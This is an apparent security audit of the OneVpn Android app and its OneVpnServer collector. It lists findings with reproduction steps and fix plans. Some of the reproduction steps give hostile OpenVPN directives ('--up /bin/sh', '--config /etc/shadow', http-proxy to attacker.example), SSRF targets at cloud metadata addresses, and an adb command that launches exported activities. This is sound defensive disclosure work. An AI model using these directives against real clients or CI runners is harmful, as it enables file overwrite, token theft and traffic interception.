# OneVPN & OneVpnServer Security and Reliability Audit

Audit date: 2026-12-22
Audited commits:
- `UrRaihanX/OneVpn` (`fix/phase1-stability`): `1607dd8`
- `UrRaihanX/OneVpnServer` (`main`): `6e005d0` (live `data` snapshot: `9844b5e`, 130 servers)

---

## Baseline Test Results (Phase 0)

| Repository | Command | Result | Notes |
|---|---|---|---|
| `OneVpn` | `JAVA_HOME=/usr/lib/jvm/java-17-openjdk-amd64 ./gradlew testDebugUnitTest --no-daemon` | **33 passed, 0 failed** | Fails on JDK 21 due to missing Kotlin `jvmTarget = "17"` (`L-01`). |
| `OneVpnServer` | `python -m unittest discover -s tests` | **21 passed, 0 failed** | Requires `requests` (`requirements.txt`). |
| Live `data` snapshot | `origin/data:servers_meta.json` | **130 servers** | VPNGate: 66 (57 TCP, 9 UDP), RiseupVPN: 32 (16 TCP, 16 UDP), `fox3000foxy/OVPN-Configs-scraper`: 32 (27 TCP, 5 UDP). |

---

## Data Flow Map

```
[External Sources]
  1. VPNGate CSV API (https://www.vpngate.net/api/iphone/)          -- base64 .ovpn + vpn/vpn
  2. RiseupVPN LEAP API (https://riseup.net/provider.json -> api.black.riseup.net/3/{config/eip-service.json,cert})
  3. Third-party GitHub repo (fox3000foxy/OVPN-Configs-scraper -> Croissant-API/OVPN-Configs-scraper)
         |
         v
[Collector: OneVpnServer/fetch_servers.py (GitHub Actions cron every 30m)]
  - patch_ovpn_config(): normalizes directives, adds filtering DNS (1.1.1.2/1.0.0.2) & pull-filter
  - deduplicate_candidates(): resolves remote host -> IPv4, keeps priority VPNGate > Riseup > Scraper
  - check_server_health(): TCP/UDP OpenVPN probe (or TCP connect when tls-auth/tls-crypt present)
  - run_end_to_end_checks(): runs `sudo openvpn` with make_safe_test_profile() + pinned `curl https://api.ipify.org`
  - filter_max_ping_servers() + MIN_SERVERS_THRESHOLD (>=5) guard
  - enrich_with_geoip(): plain HTTP POST to http://ip-api.com/batch
  - write_output_bundle(): writes servers_meta.json, servers.json, configs/<id>.ovpn
         |
         v
[Publish: UrRaihanX/OneVpnServer branch `data` (force-pushed single commit) + jsDelivr purge]
  - Triggers update-readme-dashboard.yml -> edits README.md on `main`
         |
         v
[Android App: OneVpn/ServerRepository]
  - Fetches raw.githubusercontent.com/UrRaihanX/OneVpnServer/data/{servers_meta.json,servers.json}
    (fallback: GitHub Git Trees API)
  - Encrypts cached server list & downloaded/imported profiles via SecureStore (AndroidKeyStore AES-256-GCM)
  - On connect: downloads configs/<id>.ovpn from raw.githubusercontent.com -> ConfigTools.sanitizeOvpn/sanitizeWireGuard
         |
         v
[VPN Core: VpnController -> OpenVpnEngine / WireGuardEngine / KillSwitchService]
  - OpenVpnEngine: ConfigTools.applyOpenVpnOptions -> ics-openvpn ConfigParser -> VpnProfile -> OpenVPNService (libovpnexec.so)
  - WireGuardEngine: ConfigTools.applyWireGuardTunnel -> com.wireguard.android:tunnel GoBackend -> GoBackend$VpnService + StatusService
  - KillSwitchService: blackhole VpnService (0.0.0.0/0, ::/0, excludes own package) started on unexpected tunnel drop
```

---

## Verification of Initial Leads (A.1 – A.8)

| Lead | Verdict | Finding ID | Evidence |
|---|---|---|---|
| 1. DNS leak (`sanitizeOvpn` vs `pull-filter`) | **Confirmed (dual bug)** | `H-01` | `ConfigTools.kt:22` strips `dhcp-option`, leaves `pull-filter ignore "dhcp-option DNS"`. When `effectiveDns()` is empty, `OpenVPNService.openTun()` gets 0 DNS servers (`warn_no_dns`) -> ISP DNS leak. Reverse bug: `VpnProfile.mOverrideDNS` does NOT add `pull-filter ignore "dhcp-option DNS"`, so imported profiles still accept server-pushed DNS even with Custom DNS on. |
| 2. Blocklist sanitizer bypass | **Confirmed** | `C-02` | `ConfigTools.kt:17-133` allows `log`, `log-append`, `status`, `writepid`, `management-*`, `daemon`, `http-proxy`, `socks-proxy`, `push-peer-info`, `compress`/`allow-compression`, and passes inner lines of unknown `<tag>` / `<connection>` blocks directly into `mCustomConfigOptions` -> `libovpnexec.so`. |
| 3. CI security & `make_safe_test_profile` | **Confirmed** | `C-01`, `M-08` | `update.yml` runs `sudo openvpn` on third-party `.ovpn` files inside the `contents: write` job with persisted credentials and `GITHUB_TOKEN`. `make_safe_test_profile` is bypassed by `--` prefix (`--plugin`, `--config`, `--log`), `<connection>` blocks, `status`, `tls-export-cert`, and file-path directives. Actions use mutable `@v6`/`@v4` tags. |
| 4. Untrusted scraped source MITM risk | **Confirmed** | `H-05` | All 32 published `fox3000foxy` profiles use `tls-version-min 1.0`, `AES-128-CBC`, `SHA1`, `ISRG Root X1` CA, and NO `remote-cert-tls server` or `verify-x509-name`. Collector also sends `GITHUB_TOKEN` to `raw.githubusercontent.com`. |
| 5. RiseupVPN private key on public `data` branch | **Confirmed** | `H-06` | All 32 Riseup profiles embed the same anonymous LEAP client cert (`notAfter` ~35 days) and private key in the public `data` branch. Removing it from `data` breaks older app versions (`Hard Rule 5`), so app-side per-device cert fetching is implemented while removal from `data` requires user decision. |
| 6. `tls-auth`/`tls-crypt` health checks | **Confirmed** | `M-01` | `check_udp_health(..., has_tls_key=True)` calls `check_tcp_health` (TCP connect only), causing false positives for broken UDP and false negatives for UDP-only servers; initial OpenVPN probe packet ID is 1/256 instead of 0. |
| 7. Updater web fallback & UX | **Confirmed** | `M-02` | `fetchViaWebFallback()` returns `sha256 = null` and release tag URL without attempting `OneVPN.apk.sha256`; UI button still says "Download"; Home `UpdateDialog` dismisses progress/errors; no concurrency guard in `download()`. |
| 8. `credentialsFor` `vpn/vpn` fallback | **Confirmed** | `H-07` | `VpnController.kt:348` sends `"vpn"/"vpn"` for ANY OpenVPN server/imported profile with `auth-user-pass`, not just VPNGate. |

---

## Detailed Findings

### Critical

#### C-01 — CI Privilege Escalation & Root OpenVPN Sandbox Bypass in Collector
- **Severity**: Critical
- **Location**: `OneVpnServer/.github/workflows/update.yml:11-76`, `OneVpnServer/fetch_servers.py:743-851`
- **Reproduce**:
  1. Commit an `.ovpn` file to `fox3000foxy/OVPN-Configs-scraper` containing `--status /tmp/pwn 1`, `--config /etc/shadow`, `--log /home/runner/work/...`, or `<connection>\nhttp-proxy 169.254.169.254 80\n</connection>`.
  2. `make_safe_test_profile()` checks `parts[0].lower()` without stripping leading `--` and passes all lines inside `<connection>...</connection>` verbatim.
  3. `run_openvpn_end_to_end()` executes `sudo openvpn --config test.ovpn` as `root` in the same job that holds `permissions: contents: write`, `secrets.GITHUB_TOKEN`, and `.git/config` credentials.
- **Impact**: Arbitrary file overwrite/read as root on the runner, SSRF to cloud/runner services, and potential compromise of `GITHUB_TOKEN` to tamper with `data` or `main` branches.
- **Fix Plan**:
  1. Replace `make_safe_test_profile()` blocklist with a strict directive allowlist (normalizing leading `--`, rejecting `<connection>` and non-crypto inline tags, disallowing file-path arguments and proxy directives, pinning `remote <validated_public_ipv4> <port>`).
  2. Run `sudo openvpn` with minimal sanitized environment (no `GITHUB_TOKEN`), `--user nobody --group nogroup` where supported or stripped env + allowlisted profile.
  3. Split `update.yml` into two jobs: `collect` (`permissions: contents: read`, `persist-credentials: false`, uploads `dist` artifact; does not pass `GITHUB_TOKEN` to E2E) and `publish` (`needs: collect`, `permissions: contents: write`, validates artifact files/schema, pushes to `data` without embedding token in git remote URL).
  4. Pin all GitHub Actions across all workflows to full commit SHAs and set `persist-credentials: false`.
- **Status**: Planned (Phase 2)

#### C-02 — Blocklist-Based OpenVPN Sanitizer Allows Dangerous Directives & Unknown Inline Blocks
- **Severity**: Critical
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/ConfigTools.kt:17-133`, `OneVpnServer/fetch_servers.py:353-432`
- **Reproduce**:
  1. Import (or receive via synced profile) an `.ovpn` containing:
     - `log /data/data/com.urraihanx.onevpn/files/imported_servers.json` or `status /path` or `writepid /path`
     - `http-proxy attacker.example 8080` (passes whenever user has no proxy configured)
     - `--script-security 2` / `--up /bin/sh` (leading `--` bypasses directive set)
     - `<connection>\nhttp-proxy attacker.example 8080\n</connection>` (lines 102–111 skip only the `<connection>` tag line and keep every line inside!)
     - `management-client`, `daemon`, `push-peer-info`, `compress lzo` / `allow-compression yes`
  2. `ConfigParser` puts all unrecognized options into `mCustomConfigOptions`, which `libovpnexec.so` executes directly.
- **Impact**: Arbitrary file overwrite inside the app sandbox, silent traffic redirection through attacker proxy, metadata leakage, VORACLE compression weakness, or engine disruption.
- **Fix Plan**:
  1. Replace `ConfigTools.sanitizeOvpn()` with a strict directive allowlist that normalizes leading `--`, tracks and skips ALL unknown `<tag>...</tag>` blocks completely (including `<connection>`), validates PEM/key content inside allowed inline blocks (`ca`, `cert`, `key`, `tls-auth`, `tls-crypt`, `tls-crypt-v2`, `extra-certs`), validates arguments for path-free safety, rejects weak ciphers/auth/TLS < 1.2, and strips proxy directives unless explicitly added by `applyOpenVpnOptions`.
  2. Apply the matching strict allowlist in `OneVpnServer/fetch_servers.py:patch_ovpn_config()`.
  3. Add comprehensive unit tests covering every bypass vector and all real provider profiles (VPNGate, RiseupVPN, scraper).
- **Status**: Planned (Phase 2)

---

### High

#### H-01 — OpenVPN Dual DNS Leak (Empty Resolver List & Unblocked Server-Pushed DNS)
- **Severity**: High
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/ConfigTools.kt:22`, `Settings.kt:136-140`, `OpenVpnEngine.kt:108-112`
- **Reproduce**:
  1. **Leak A**: With `dnsLeakProtection = false` and `dnsMode = DNS_OFF`, connect to any published server. `sanitizeOvpn()` strips `dhcp-option DNS 1.1.1.2`, leaves `pull-filter ignore "dhcp-option DNS"`, and `OpenVpnEngine` leaves `mOverrideDNS = false`. `OpenVPNService.openTun()` logs `warn_no_dns` and calls `builder.establish()` with zero DNS servers -> Android uses the underlying ISP/Wi-Fi DNS.
  2. **Leak B**: Import an `.ovpn` without `pull-filter ignore "dhcp-option DNS"`, set Custom DNS (or DNS leak protection ON), and connect. `ics-openvpn`'s `mOverrideDNS` appends `dhcp-option DNS <custom>` without blocking server-pushed `dhcp-option DNS`/`DNS6`, so server-pushed resolvers are appended to `mDnslist`.
- **Impact**: Unencrypted DNS queries leak to ISP or untrusted VPN server despite user settings.
- **Fix Plan**:
  1. Strip `pull-filter` for `dhcp-option` in `ConfigTools.sanitizeOvpn()`.
  2. In `ConfigTools.applyOpenVpnOptions()` / `OpenVpnEngine.start()`, inject `pull-filter ignore "dhcp-option DNS"` and `pull-filter ignore "dhcp-option DNS6"` whenever `options.dns.isNotEmpty()`, and omit them when `options.dns.isEmpty()` so server-pushed DNS works cleanly.
  3. Keep `dnsLeakProtection = true` by default and add unit tests for both paths.
- **Status**: Planned (Phase 2)

#### H-02 — Keystore Reset Causes Silent Permanent Loss of Imported Profiles & Credentials
- **Severity**: High
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/SecureStore.kt:359-391`, `Settings.kt:245-246`, `ServerRepository.kt:300-391,453-459`
- **Reproduce**:
  1. Any transient AndroidKeyStore failure during `SecureStore.encrypt()` (e.g., keystore daemon restart, locked device) enters `catch (first: Exception)` and immediately calls `resetKey()`, deleting `onevpn_secure_store_v1`.
  2. Every previously encrypted file (`imported_servers.json`, `imports/*.cfg`, `servers_cache.json`, `proxy_user`, `proxy_pass`) becomes permanently undecryptable.
  3. `SecureStore.decrypt()` returns `""`, so `loadImported()` returns `emptyList()` and the next import overwrites `imported_servers.json`. `Settings.save()` also writes `""` if `encrypt()` throws, wiping proxy credentials.
- **Impact**: Permanent data loss of all user-imported VPN profiles and proxy credentials.
- **Fix Plan**:
  1. Only delete/regenerate the Keystore key on `KeyPermanentlyInvalidatedException` or `UnrecoverableKeyException`; on transient failures, retry once without deleting the key and fail loudly without destroying existing ciphertext.
  2. In `Settings.save()`, preserve existing encrypted `proxy_user`/`proxy_pass` if encryption fails instead of overwriting with `""`.
  3. In `ServerRepository`, distinguish corrupt/undecryptable `imported_servers.json` from an empty file so a transient failure never overwrites saved imports.
- **Status**: Planned (Phase 2)

#### H-03 — Exported Unprotected Activities Inherited from `openvpn_library`
- **Severity**: High
- **Location**: Merged `AndroidManifest.xml` (`de.blinkt.openvpn.VPNHelper`, `LaunchVPN`, `DisconnectVPNActivity`)
- **Reproduce**: Run `adb shell am start -n com.urraihanx.onevpn/de.blinkt.openvpn.DisconnectVPNActivity` or `LaunchVPN` or `VPNHelper` from any third-party app.
- **Impact**: Any local app can pop up VPN disconnect/launch dialogs over the user or trigger unintended VPN actions without permissions.
- **Fix Plan**: Explicitly override `VPNHelper`, `LaunchVPN`, and `DisconnectVPNActivity` in `app/src/main/AndroidManifest.xml` with `android:exported="false" tools:node="merge"` (keeping internal PendingIntents working while blocking external apps).
- **Status**: Planned (Phase 2)

#### H-04 — Collector Accepts Private/Reserved IPs & Is Vulnerable to DNS Rebinding
- **Severity**: High
- **Location**: `OneVpnServer/fetch_servers.py:107-158, 799-851`
- **Reproduce**: Provide a scraped `.ovpn` with `remote 127.0.0.1 1194` or `remote 169.254.169.254 80` or `remote rebind.attacker.example 1194`. `is_valid_ipv4()` accepts all of them, and `extract_server_endpoint()` does not rewrite `remote` to the validated IP, allowing DNS rebinding between health check, E2E (`sudo openvpn`), and Android client connect.
- **Impact**: SSRF against CI runner localhost/cloud metadata and MITM/LAN redirection on user phones.
- **Fix Plan**:
  1. Validate resolved IPv4 with `ipaddress.IPv4Address(ip).is_global` (rejecting loopback, RFC1918, link-local, CGNAT `100.64.0.0/10`, multicast, reserved, unspecified).
  2. Rewrite `remote` in `make_safe_test_profile()` (and for scraped third-party profiles) to the validated public IPv4 so E2E and clients connect only to the checked IP.
- **Status**: Planned (Phase 2)

#### H-05 — Untrusted Third-Party Scraped Profiles (MITM Risk) & Token Leak to `raw.githubusercontent.com`
- **Severity**: High
- **Location**: `OneVpnServer/fetch_servers.py:660-714, 353-432`
- **Reproduce**:
  1. `fetch_github_ovpn_repository()` downloads from `fox3000foxy/OVPN-Configs-scraper` (redirects to `Croissant-API/OVPN-Configs-scraper`) and sends `Authorization: Bearer $GITHUB_TOKEN` to `raw.githubusercontent.com`.
  2. Published scraped profiles have `tls-version-min 1.0`, `AES-128-CBC`, `SHA1`, `ISRG Root X1` CA, and NO `remote-cert-tls server` or `verify-x509-name` — any attacker with a free Let's Encrypt cert can MITM connections on local networks.
- **Impact**: Potential MITM interception of user traffic through attacker-controlled or spoofed scraped servers; unnecessary token exposure on public raw URLs.
- **Fix Plan**:
  1. Never send `Authorization` header to `raw.githubusercontent.com` for public repos.
  2. Enforce strict allowlist + `tls-version-min 1.2` + reject weak ciphers/auth + reject profiles without `<ca>` + strip inline `<auth-user-pass>` and proxies + add `remote-cert-tls server` where compatible (verified via live collector test).
  3. **User decision required**: Removing `fox3000foxy/OVPN-Configs-scraper` entirely removes a server source (32/130 servers); flagged in final report for user decision per Hard Rules.
- **Status**: Planned (hardening in Phase 2; removal needs user decision)

#### H-06 — Shared RiseupVPN Private Key Published in Public `data` Branch (~35-day Expiry)
- **Severity**: High
- **Location**: `OneVpnServer/fetch_servers.py:510-530, 631-635`; `OneVpn/ServerRepository.kt`
- **Reproduce**: Inspect `origin/data:configs/riseup_*.ovpn`: all 32 files embed the identical anonymous LEAP client certificate (`CN=UNLIMITED`, valid ~35 days) and private key in plaintext on GitHub/jsDelivr.
- **Impact**: Violates Riseup's per-client ephemeral certificate model, exposes a live private key publicly, and causes cached Riseup profiles in the app to fail once expired.
- **Fix Plan**:
  1. In the Android app (`ServerRepository.kt`), fetch a fresh per-device anonymous client cert/key directly from Riseup's LEAP API (`https://api.black.riseup.net/3/cert`, cached encrypted locally with expiry check) and inject it into Riseup profiles at connect time instead of relying on the shared public key! (Falls back to embedded cert only if direct cert fetch fails offline.)
  2. **User decision required**: Stopping `OneVpnServer` from embedding `<cert>/<key>` in `data` branch profiles would break older installed app versions (`<= 2.0.2`). Keep backward compatibility until user confirms dropping legacy app support.
- **Status**: Planned (app-side per-device fetch in Phase 2; `data` branch removal needs user decision)

#### H-07 — `credentialsFor` Falls Back to Hardcoded `vpn`/`vpn` for Every Provider
- **Severity**: High
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/vpn/VpnController.kt:345-349`
- **Reproduce**: Import any OpenVPN profile containing `auth-user-pass` without credentials, or connect to a scraped profile requiring auth. `credentialsFor()` sends `"vpn"` / `"vpn"`.
- **Impact**: Unintended credential submission to arbitrary/imported servers instead of a clear auth error.
- **Fix Plan**: Limit the `"vpn"/"vpn"` fallback strictly to `!server.imported && server.isPublicFree` (VPNGate). For other servers without credentials, return `"" to ""` and surface a clear authentication error if `requiresAuthUserPass(config)` is true.
- **Status**: Planned (Phase 2)

#### H-08 — Non-Atomic/Concurrent File Writes & Unbounded HTTP Response Reads
- **Severity**: High
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/ServerRepository.kt:105,136,311,348,364,371,381,388,449`, `UpdateManager.kt:69,267,287`, `LeakChecker.kt:109,149,170,185`
- **Reproduce**: Run `sync()`, `pingAll()`, and `importConfig()` concurrently or interrupt app mid-write; or serve an oversized HTTP response.
- **Impact**: Corrupt JSON/config files on crash or concurrent write race; OOM crash on oversized HTTP responses.
- **Fix Plan**:
  1. Add atomic temp-file-and-rename writes + `Mutex` serialization for cache and import stores in `ServerRepository`.
  2. Add bounded response-body reading across `ServerRepository`, `UpdateManager`, and `LeakChecker` (plus max APK size cap in `UpdateManager`).
- **Status**: Planned (Phase 2)

#### H-09 — `VpnController` & `WireGuardEngine` Concurrency Races
- **Severity**: High
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/vpn/VpnController.kt:112-115,237,242-295,409-428,480-490`, `WireGuardEngine.kt:83-165`
- **Reproduce**:
  1. Tap Server A, then immediately tap Server B while A is in `fetchConfig()` (`Stage.PREPARING`, `active == null`). Job A cancels without resetting stage or timeout; Job B calls `active?.stop()` (no-op) and hangs 4s in `waitUntilIdle()`, failing with `"Previous VPN session did not close in time"`.
  2. Call `WireGuardEngine.stop()` then immediately `start()`: `stopRequested = false` is written outside `lock`, masking the stop from an in-flight `start()`.
  3. `scheduleFailover()` and `onPermissionResult()` launch untracked coroutines bypassing `connectJob`/`connectLock`.
- **Impact**: Broken rapid server switching, stuck states, leaked timeout/failover jobs, unexpected disconnects.
- **Fix Plan**:
  1. Track all connect/failover/permission launches via `connectJob` + `connectLock`, reset state & cancel timeout on `CancellationException`, and handle `active == null` when stage is `PREPARING` without waiting 4s; guard server switches with a `switching` flag so Kill Switch does not falsely fire.
  2. Replace `WireGuardEngine.stopRequested` with a monotonic `AtomicLong` session token checked throughout `start()`/`stop()`/`onStateChange()`.
- **Status**: Planned (Phase 2)

---

### Medium

#### M-01 — Collector Health Checks Misclassify `tls-auth`/`tls-crypt` Endpoints
- **Severity**: Medium
- **Location**: `OneVpnServer/fetch_servers.py:160-241`
- **Reproduce**: Pass a UDP profile containing `tls-auth` to `check_udp_health()`: it ignores UDP and runs `check_tcp_health()`. A UDP-only server is wrongly rejected; a server with broken UDP but open TCP is falsely marked healthy. Also TCP/UDP hard-reset probes send `msg_packet_id` = 256 / 1 instead of 0.
- **Impact**: False positives (dead UDP profiles published) and false negatives (valid UDP-only TLS-keyed servers dropped).
- **Fix Plan**:
  1. Fix initial OpenVPN `P_CONTROL_HARD_RESET_CLIENT_V2` packet ID to `0` (`\x00\x00\x00\x00`).
  2. For UDP with `tls-auth`/`tls-crypt`: check companion TCP if open (recording RTT), and if TCP fails, run a UDP send/ICMP-refused check (rejecting explicit `ConnectionRefusedError` / unreachable rather than blindly dropping UDP-only TLS-keyed endpoints) and mark TLS-keyed endpoints for E2E verification.
- **Status**: Planned (Phase 2)

#### M-02 — Updater Web Fallback, Missing Progress UI & Download Hardening
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/system/UpdateManager.kt:56-163,226-252`, `SettingsSystem.kt:98-114,310-343`, `MainActivity.kt:238-240`
- **Reproduce**: Trigger GitHub API 403/429 rate limit -> `fetchViaWebFallback()` returns `sha256 = null` and tag page URL; button still reads "Download". Also tapping Download in Home `UpdateDialog` closes the dialog and hides download progress/install prompt. Double-tapping Download corrupts `onevpn-update.apk.part`.
- **Impact**: Confusing update UX, impossible in-app updates when rate-limited even though `OneVPN.apk` and `OneVPN.apk.sha256` exist at the deterministic tag URL, and download race condition.
- **Fix Plan**:
  1. In `fetchViaWebFallback()`, probe `https://github.com/UrRaihanX/OneVpn/releases/download/<tag>/OneVPN.apk.sha256` (and HEAD/verify `OneVPN.apk` exists) to enable verified in-app updates even during API rate limits; otherwise expose `canDownloadInApp` and show clear `"Open release page"` label.
  2. Validate `downloadUrl` starts with `https://github.com/UrRaihanX/OneVpn/releases/download/`, cap APK size (100 MB), serialize downloads with a `Mutex`/guard, strengthen multi-signer signature comparison, and show an in-app snackbar/banner or keep user informed when download starts from `UpdateDialog`.
- **Status**: Planned (Phase 2)

#### M-03 — WireGuard Split-Tunnel Injection, Split-Half LAN Bypass & Uninstalled App Crash
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/ConfigTools.kt:142-195,324-366`, `WireGuardEngine.kt:71-78`
- **Reproduce**:
  1. Import a WireGuard `.conf` containing `ExcludedApplications = com.android.chrome` with Split Tunneling OFF -> Chrome silently bypasses VPN.
  2. Enable `allowLan` with a WireGuard config having `AllowedIPs = 0.0.0.0/1, 128.0.0.0/1` -> LAN bypass is skipped; `169.254.0.0/16` link-local is also not excluded.
  3. Uninstall an app that is saved in `prefs.splitApps` -> WireGuard `GoBackend` can fail with `NameNotFoundException`.
- **Impact**: Unexpected VPN bypass from untrusted WireGuard configs, broken LAN bypass, or WireGuard connect failure.
- **Fix Plan**:
  1. Strip `IncludedApplications` / `ExcludedApplications` in `ConfigTools.sanitizeWireGuard()`.
  2. Support split-half `0.0.0.0/1, 128.0.0.0/1` in LAN bypass and include `169.254.0.0/16` in `privateRanges`; avoid duplicating `::/0` when `::/1, 8000::/1` is present.
  3. Filter `options.splitApps` to installed packages before passing to `WireGuardEngine`.
- **Status**: Planned (Phase 2)

#### M-04 — OpenVPN Imported IPv6 Route Leak & Upstream `openvpn_library` Crash Bug
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/vpn/OpenVpnEngine.kt:116`, `app/build.gradle.kts:118`
- **Reproduce**:
  1. Connect to an imported OpenVPN server that pushes `ifconfig-ipv6`/`route-ipv6` while `blockIpv6 == true`: `mBlockUnusedAddressFamilies` only blocks IPv6 when no IPv6 address is assigned.
  2. While connected via OpenVPN, set device clock backward -> `openvpn_library:ccd61bc39b` throws uncaught `NumberFormatException: "0-17"` on the management thread, crashing the app and dropping the tunnel (fixed upstream in `b556517829`).
- **Impact**: IPv6 leak on dual-stack imported profiles; process crash on NTP/manual clock step back.
- **Fix Plan**:
  1. Inject `pull-filter ignore "route-ipv6"` and `pull-filter ignore "ifconfig-ipv6"` in `ConfigTools.applyOpenVpnOptions()` whenever `blockIpv6 == true`.
  2. Update `com.github.nizwar:openvpn_library` pin from `ccd61bc39b` to `b556517829` (verified HTTP 200 on JitPack).
- **Status**: Planned (Phase 2)

#### M-05 — Server Config Integrity (`config_sha256`), Tree API Path Traversal & Cache Collisions
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/ServerRepository.kt:175-185,251-274,299-313,461`, `OneVpnServer/fetch_servers.py:1101-1125`
- **Reproduce**: `servers_meta.json` contains no hash for `configs/*.ovpn`; `serverFromPath()` does not reject `..` or `\` segments; `safeName("a/b.ovpn") == safeName("a_b.ovpn")`.
- **Impact**: Stale CDN/partial update mismatch goes undetected; filename collision in config cache.
- **Fix Plan**:
  1. Add optional backward-compatible `config_sha256` field per server in `fetch_servers.py` and verify it in `ServerRepository.fetchConfig()` when present.
  2. Enforce strict path validation in both `parseServers()` and `serverFromPath()`, and include a short SHA-256 suffix in cache filenames to prevent collisions.
  3. Document Ed25519 manifest signing (requires CI private key -> user decision).
- **Status**: Planned (Phase 2)

#### M-06 — Android 12+ D2D Data Extraction & Kill Switch Limitations / Visibility
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/AndroidManifest.xml:23,31`, `KillSwitchService.kt`, `HomeScreen.kt`
- **Reproduce**:
  1. `android:allowBackup="false"` does not prevent Android 12+ device-to-device transfer without `android:dataExtractionRules`.
  2. Between tunnel drop (`Stage.IDLE`) and `KillSwitchService.onStartCommand()`, there is a brief leak window (or longer if Android 12+ refuses background FGS start). Additionally, when `KillSwitchService.active` is true, `HomeScreen` shows `IDLE` with no banner or Unblock button.
- **Impact**: Encrypted files transferred without Keystore key break on new device; user cannot see or release Kill Switch inside the app if notifications are disabled.
- **Fix Plan**:
  1. Add `res/xml/data_extraction_rules.xml` excluding all domains from cloud-backup and device-transfer, and reference it in `AndroidManifest.xml`.
  2. Expose `KillSwitchService.activeFlow: StateFlow<Boolean>` so `HomeScreen` displays a clear Kill Switch active banner with Reconnect/Unblock actions.
  3. Document honestly in `MANUAL_TEST.md` and `AUDIT.md` that only Android System Always-on VPN + "Block connections without VPN" is 100% gap-free, and WebRTC cannot be directly controlled by a `VpnService` app.
- **Status**: Planned (Phase 2)

#### M-07 — Main-Thread Blocking Disk & Keystore I/O
- **Severity**: Medium
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/vpn/VpnController.kt:164`, `OpenVpnEngine.kt:353-360`, `SettingsSystem.kt:128,163`
- **Reproduce**: Trigger Quick Settings tile / launch auto-connect -> `connectPreferred()` runs `picker.lastUsed()` on `Dispatchers.Main.immediate`, reading & AES-GCM decrypting `servers_cache.json` and `imported_servers.json` on the main thread. `OpenVpnEngine.clearOpenVpnLogCache()` and `LogExport.writeTo`/`shareIntent` also perform file I/O on main thread.
- **Impact**: UI jank / potential ANR on slower phones or large caches.
- **Fix Plan**: Move `picker.lastUsed()` into `withContext(Dispatchers.IO)`, run `clearOpenVpnLogCache()` on a background executor/thread, and run `LogExport` file writes off the main thread.
- **Status**: Planned (Phase 2)

#### M-08 — Collector Workflow Hardening, Response Limits, Dashboard Escaping & `requests` Pin
- **Severity**: Medium
- **Location**: `OneVpnServer/.github/workflows/{update.yml,validate.yml,update-readme-dashboard.yml}`, `fetch_servers.py:27,434-707`, `requirements.txt`
- **Reproduce**: Unpinned `@v4`/`@v6` actions; no response size limit on external HTTP downloads; `update-readme-dashboard.yml` interpolates country names directly into Markdown table; `requirements.txt` allows `requests 2.32.0` (CVE-2024-47081 fixed in 2.32.4); default `GITHUB_REPOSITORY` is stale `UrRaihanX/onevpn-api`; `__pycache__/*.pyc` tracked in git.
- **Impact**: Supply-chain risk, collector DoS via huge response, Markdown injection in README, stale config URLs on local runs.
- **Fix Plan**: Pin all actions to commit SHAs, add `persist-credentials: false`, add bounded HTTP reads in `fetch_servers.py`, sanitize Markdown cells in dashboard script, update `requirements.txt` to `requests>=2.32.4,<3.0.0`, fix default repo name, remove tracked `.pyc` and add `.gitignore`.
- **Status**: Planned (Phase 2)

#### M-09 — Plain HTTP GeoIP Lookup in Collector
- **Severity**: Medium
- **Location**: `OneVpnServer/fetch_servers.py:244-350`
- **Reproduce**: `GEO_URL = "http://ip-api.com/batch"` sends server IP batches and receives location/ISP metadata over plaintext HTTP.
- **Impact**: On-path attacker can spoof country/city/ISP/flag metadata in `servers_meta.json` (cannot alter `.ovpn` tunnel endpoints or crypto).
- **Fix Plan**: Strictly sanitize and bound-check all returned GeoIP fields (2-letter country/continent codes, finite lat/lon ranges, stripped control chars, capped string lengths). Note in final report that HTTPS requires either a paid `ip-api.com` key or migrating to an offline HTTPS-downloaded GeoIP database (user decision per Hard Rules).
- **Status**: Partially mitigated (validation in Phase 2; HTTPS provider migration needs user decision)

#### M-10 — Open-Source / GPL-2.0 License Obligations
- **Severity**: Medium
- **Location**: `OneVpn/app/build.gradle.kts:118` (`com.github.nizwar:openvpn_library`, GPL-2.0)
- **Reproduce**: `nizwar/openvpn_library` (fork of `ics-openvpn` + OpenVPN 2.7) is licensed under **GNU GPL v2**. `OneVpn` currently ships no `LICENSE` file and no third-party license notices (GPL-2.0, Apache-2.0 for WireGuard/OkHttp, OFL-1.1 for bundled fonts).
- **Impact**: Distributing APK binaries without GPL-2.0 license text, copyright notices, and corresponding source availability violates GPL-2.0.
- **Fix Plan**: Add `THIRD_PARTY_LICENSES.md` documenting all dependencies and licenses (without changing the user's repo license unilaterally) and report the GPL-2.0 compliance requirement clearly in the final report.
- **Status**: Planned (Phase 2)

---

### Low

#### L-01 — Gradle Build Fails on JDK 21 Due to Missing Kotlin `jvmTarget`
- **Severity**: Low
- **Location**: `OneVpn/app/build.gradle.kts:65-70`
- **Fix Plan**: Add `kotlinOptions { jvmTarget = "17" }` matching `compileOptions`.
- **Status**: Planned (Phase 2)

#### L-02 — `AppLog` Secret Redaction Gaps & Unsynchronized Version Bump
- **Severity**: Low
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/data/AppLog.kt:21,63-71`
- **Fix Plan**: Redact PEM private key blocks/headers (`BEGIN ... PRIVATE KEY`), `Authorization:`/`Bearer` tokens, and `auth-token` values; move `_version` increment inside `synchronized(lock)`.
- **Status**: Planned (Phase 2)

#### L-03 — `ActivityScreen` Reports IPv6 "Blocked" Before Any Leak Test Runs
- **Severity**: Low
- **Location**: `OneVpn/app/src/main/java/com/urraihanx/onevpn/ui/ActivityScreen.kt:234-242`
- **Fix Plan**: Display `"—"` when `!leak.checking && leak.checkedAtMs == 0L`.
- **Status**: Planned (Phase 2)

#### L-04 — Pull-to-Refresh Pings Stale List & Quick Connect Lacks Double-Tap Guard
- **Severity**: Low
